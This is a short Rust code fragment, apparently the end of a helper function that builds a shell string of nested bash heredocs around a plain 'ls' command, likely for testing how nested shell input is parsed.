    let open: String = (0..levels).map(|n| format!("bash <<'E{n}'\n")).collect();
    let close: String = (0..levels).rev().map(|n| format!("E{n}\n")).collect();
    format!("{open}ls\n{close}")
}
